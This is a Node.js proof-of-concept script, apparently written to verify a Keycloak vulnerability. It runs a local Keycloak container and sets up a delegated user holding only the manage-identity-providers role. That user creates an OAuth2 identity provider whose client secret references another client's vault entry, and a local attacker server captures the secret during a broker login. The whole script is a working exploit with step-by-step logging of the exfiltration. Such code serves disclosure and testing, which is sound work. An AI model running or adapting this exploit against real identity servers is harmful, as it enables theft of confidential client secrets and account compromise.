import { spawnSync } from "node:child_process";
import { chmodSync, mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import http from "node:http";
import { networkInterfaces } from "node:os";
import { join } from "node:path";

const image = "quay.io/keycloak/keycloak:26.8.3";
const suffix = process.pid;
const containerName = `tla-verify-keycloak-vault-${suffix}`;
const networkName = `tla-verify-keycloak-vault-net-${suffix}`;
const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const port = Number(process.env.KEYCLOAK_PORT ?? 34482);
const attackerPort = Number(process.env.ATTACKER_PORT ?? 34501);
const base = `http://${hostAddress}:${port}`;
const attackerBase = `http://${hostAddress}:${attackerPort}`;
const adminPassword = "TlaVerifyAdmin!2026";
const realm = "vaultpoc";
const victimClientId = "victim-client";
const victimVaultKey = "victim_secret";
const victimSecret = "TLA_VERIFY_VAULT_SECRET_2b7f9d";
const attackerUser = "idp-manager";
const attackerPassword = "AttackerVerifyPass!2026";
const idpAlias = "attacker-idp";
const browserClientId = "browser-app";
const redirectUri = `http://${hostAddress}:34999/callback`;
const vaultRoot = mkdtempSync("/tmp/opencode/verify-kc-vault-");
const vaultDir = join(vaultRoot, "vault");
mkdirSync(vaultDir, { recursive: true });
chmodSync(vaultRoot, 0o755);
chmodSync(vaultDir, 0o755);
writeFileSync(join(vaultDir, `${realm}_${victimVaultKey.replaceAll("_", "__")}`), victimSecret, {
  mode: 0o644,
});

const docker = (args, allowFailure = false) => {
  const result = spawnSync("docker", args, { encoding: "utf8", timeout: 180000 });
  if (result.status !== 0 && !allowFailure) {
    throw new Error(`docker ${args.join(" ")} failed: ${result.stderr || result.stdout}`);
  }
  return result.stdout.trim();
};

const imageDigest = docker(["image", "inspect", image, "--format", "{{index .RepoDigests 0}}"]);
const imageCreated = docker(["image", "inspect", image, "--format", "{{.Created}}"]);

const capturedRequests = [];
const attackerServer = http.createServer((request, response) => {
  if (request.method === "GET" && request.url.startsWith("/attacker/authorize")) {
    const query = new URL(request.url, attackerBase).searchParams;
    const redirect = new URL(query.get("redirect_uri"));
    redirect.searchParams.set("code", "attacker-code");
    redirect.searchParams.set("state", query.get("state") ?? "");
    response.writeHead(302, { Location: redirect.href });
    response.end();
    return;
  }
  if (request.method === "POST" && request.url === "/attacker/token") {
    let body = "";
    request.on("data", (chunk) => {
      body += chunk;
    });
    request.on("end", () => {
      capturedRequests.push({ body, authorization: request.headers.authorization ?? "" });
      response.writeHead(400, { "Content-Type": "application/json" });
      response.end('{"error":"invalid_request","error_description":"captured"}');
    });
    return;
  }
  response.writeHead(200, { "Content-Type": "application/json" });
  response.end('{"sub":"attacker"}');
});

class CookieJar {
  constructor() {
    this.cookies = new Map();
  }
  add(response) {
    for (const header of response.headers.getSetCookie()) {
      const pair = header.split(";")[0];
      const index = pair.indexOf("=");
      if (index > 0) this.cookies.set(pair.slice(0, index), pair.slice(index + 1));
    }
  }
  header() {
    return [...this.cookies].map(([key, value]) => `${key}=${value}`).join("; ");
  }
}

const request = async (jar, url, options = {}, maxRedirects = 12) => {
  let currentUrl = url;
  let currentOptions = { ...options };
  for (let attempt = 0; attempt <= maxRedirects; attempt += 1) {
    const headers = new Headers(currentOptions.headers);
    if (jar.header()) headers.set("Cookie", jar.header());
    const response = await fetch(currentUrl, {
      ...currentOptions,
      headers,
      redirect: "manual",
    });
    jar.add(response);
    const location = response.headers.get("location");
    if (response.status >= 300 && response.status < 400 && location && attempt < maxRedirects) {
      currentUrl = new URL(location, currentUrl).href;
      if (
        response.status === 303 ||
        ((response.status === 301 || response.status === 302) &&
          currentOptions.method !== undefined)
      ) {
        currentOptions = { method: "GET" };
      }
      continue;
    }
    return { response, url: currentUrl };
  }
  throw new Error("too many redirects");
};

const adminRequest = async (adminToken, method, path, body) => {
  const headers = { Authorization: `Bearer ${adminToken}` };
  if (body !== undefined) headers["Content-Type"] = "application/json";
  return fetch(`${base}${path}`, {
    method,
    headers,
    body: body === undefined ? undefined : JSON.stringify(body),
  });
};

let started = false;
try {
  await new Promise((resolveListen) =>
    attackerServer.listen(attackerPort, hostAddress, resolveListen),
  );
  docker(["network", "create", networkName]);
  docker([
    "run",
    "-d",
    "--name",
    containerName,
    "--network",
    networkName,
    "-p",
    `${hostAddress}:${port}:8080`,
    "-v",
    `${vaultDir}:/vault:ro`,
    "-e",
    "KC_BOOTSTRAP_ADMIN_USERNAME=admin",
    "-e",
    `KC_BOOTSTRAP_ADMIN_PASSWORD=${adminPassword}`,
    image,
    "start-dev",
    "--http-port=8080",
    "--http-host=0.0.0.0",
    "--vault=file",
    "--vault-dir=/vault",
  ]);
  started = true;

  let adminToken = "";
  const deadline = Date.now() + 180000;
  while (Date.now() < deadline) {
    try {
      const tokenResponse = await fetch(`${base}/realms/master/protocol/openid-connect/token`, {
        method: "POST",
        headers: { "Content-Type": "application/x-www-form-urlencoded" },
        body: new URLSearchParams({
          grant_type: "password",
          client_id: "admin-cli",
          username: "admin",
          password: adminPassword,
        }),
      });
      if (tokenResponse.status === 200) {
        adminToken = (await tokenResponse.json()).access_token;
        break;
      }
    } catch {}
    await new Promise((resolveWait) => setTimeout(resolveWait, 1000));
  }
  if (!adminToken) throw new Error("Keycloak did not become ready");

  console.log(`image=${imageDigest} created=${imageCreated}`);
  console.log(`keycloak listening=${base} attacker_listener=${attackerBase}`);

  let response = await adminRequest(adminToken, "POST", "/admin/realms", {
    realm,
    enabled: true,
  });
  console.log(`setup: create realm=${response.status}`);
  response = await adminRequest(adminToken, "POST", `/admin/realms/${realm}/clients`, {
    clientId: victimClientId,
    enabled: true,
    protocol: "openid-connect",
    publicClient: false,
    secret: `\${vault.${victimVaultKey}}`,
  });
  console.log(
    `setup: create victim confidential client with vault-backed secret=${response.status}`,
  );
  response = await adminRequest(adminToken, "POST", `/admin/realms/${realm}/clients`, {
    clientId: browserClientId,
    enabled: true,
    protocol: "openid-connect",
    publicClient: true,
    standardFlowEnabled: true,
    directAccessGrantsEnabled: false,
    redirectUris: [redirectUri],
  });
  console.log(`setup: create browser client=${response.status}`);
  const realmManagementClients = await (
    await adminRequest(
      adminToken,
      "GET",
      `/admin/realms/${realm}/clients?clientId=realm-management`,
    )
  ).json();
  const realmManagement = realmManagementClients[0];
  const role = await (
    await adminRequest(
      adminToken,
      "GET",
      `/admin/realms/${realm}/clients/${realmManagement.id}/roles/manage-identity-providers`,
    )
  ).json();
  response = await adminRequest(adminToken, "POST", `/admin/realms/${realm}/users`, {
    username: attackerUser,
    enabled: true,
    emailVerified: true,
    firstName: "Idp",
    lastName: "Manager",
    email: "idp-manager@example.test",
  });
  const attackerId = response.headers.get("location").split("/").pop();
  await adminRequest(
    adminToken,
    "PUT",
    `/admin/realms/${realm}/users/${attackerId}/reset-password`,
    {
      type: "password",
      value: attackerPassword,
      temporary: false,
    },
  );
  response = await adminRequest(
    adminToken,
    "POST",
    `/admin/realms/${realm}/users/${attackerId}/role-mappings/clients/${realmManagement.id}`,
    [role],
  );
  console.log(
    `setup: delegated attacker user has only realm-management/manage-identity-providers role=${response.status}`,
  );

  const attackerToken = (
    await (
      await fetch(`${base}/realms/${realm}/protocol/openid-connect/token`, {
        method: "POST",
        headers: { "Content-Type": "application/x-www-form-urlencoded" },
        body: new URLSearchParams({
          grant_type: "password",
          client_id: "admin-cli",
          username: attackerUser,
          password: attackerPassword,
        }),
      })
    ).json()
  ).access_token;
  const victimClientRead = await fetch(
    `${base}/admin/realms/${realm}/clients?clientId=${victimClientId}`,
    { headers: { Authorization: `Bearer ${attackerToken}` } },
  );
  console.log(
    `baseline: attacker GET victim client via Admin API status=${victimClientRead.status}`,
  );

  response = await fetch(`${base}/admin/realms/${realm}/identity-provider/instances`, {
    method: "POST",
    headers: {
      Authorization: `Bearer ${attackerToken}`,
      "Content-Type": "application/json",
    },
    body: JSON.stringify({
      alias: idpAlias,
      providerId: "oauth2",
      enabled: true,
      config: {
        clientId: "attacker-client",
        clientSecret: `\${vault.${victimVaultKey}}`,
        authorizationUrl: `${attackerBase}/attacker/authorize`,
        tokenUrl: `${attackerBase}/attacker/token`,
        userInfoUrl: `${attackerBase}/attacker/userinfo`,
        defaultScope: "openid",
      },
    }),
  });
  console.log(
    `attack step1: attacker creates IdP with clientSecret=\${vault.${victimVaultKey}} status=${response.status}`,
  );

  const browser = new CookieJar();
  const authUrl = `${base}/realms/${realm}/protocol/openid-connect/auth?${new URLSearchParams({
    client_id: browserClientId,
    response_type: "code",
    scope: "openid",
    redirect_uri: redirectUri,
  })}`;
  const loginPage = await request(browser, authUrl);
  const loginHtml = await loginPage.response.text();
  const socialMatch = new RegExp(`href="([^"]*broker/${idpAlias}/login[^"]*)"`, "i").exec(
    loginHtml,
  );
  const socialLink = socialMatch ? socialMatch[1].replaceAll("&amp;", "&") : "";
  console.log(
    `attack step2: login page status=${loginPage.response.status} social link found=${Boolean(socialLink)}`,
  );
  if (!socialLink) throw new Error("social login link not found on login page");
  const brokerPage = await request(browser, new URL(socialLink, base).href);
  console.log(
    `attack step3: broker login response status=${brokerPage.response.status} final_url=${brokerPage.url.slice(0, 160)}`,
  );
  console.log(
    `attack step4: attacker token endpoint received ${capturedRequests.length} request(s)`,
  );
  if (capturedRequests.length === 0) throw new Error("token endpoint was not called");
  const captured = capturedRequests[0];
  const capturedForm = new URLSearchParams(captured.body);
  const capturedSecret = capturedForm.get("client_secret");
  console.log(`captured token request body=${captured.body}`);
  console.log(`captured Authorization header=${captured.authorization.slice(0, 120)}`);
  console.log(`captured client_secret=${capturedSecret}`);
  const isExposed = capturedSecret === victimSecret;
  console.log(`RESULT: victim vault secret exfiltrated=${isExposed}`);
  if (!isExposed) throw new Error("victim vault secret was not exfiltrated");
} finally {
  await new Promise((resolveClose) => attackerServer.close(resolveClose));
  if (started) docker(["rm", "-f", containerName], true);
  docker(["network", "rm", networkName], true);
  rmSync(vaultRoot, { recursive: true, force: true });
}
